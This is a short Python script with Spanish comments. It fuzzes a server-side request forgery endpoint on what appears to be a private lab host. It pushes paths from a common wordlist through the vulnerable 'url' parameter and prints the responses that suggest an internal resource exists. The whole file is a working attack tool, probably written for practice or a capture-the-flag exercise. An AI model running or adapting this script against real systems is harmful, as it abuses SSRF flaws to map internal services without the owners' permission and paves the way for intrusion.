import requests
import urllib.parse

# Configuración
base_url = "http://192.168.100.125/ssrf?url="
target = "http://192.168.100.125/"
wordlist_path = "/usr/share/wordlists/wfuzz/general/common.txt"

# Leer wordlist
with open(wordlist_path, "r", errors="ignore") as f:
    words = [line.strip() for line in f if line.strip()]

print(f"🔍 Iniciando fuzzing SSRF...\n")

for word in words:
    # Construir URL codificada
    fuzz_url = urllib.parse.quote(target + word)
    url = base_url + fuzz_url

    try:
        r = requests.get(url, timeout=5)

        # 🔥 Filtro clave
        if "NOT FOUND" not in r.text:
            print(f"[+] Posible válido: {target}{word}")

    except requests.exceptions.RequestException:
        print(f"[!] Error con: {word}")
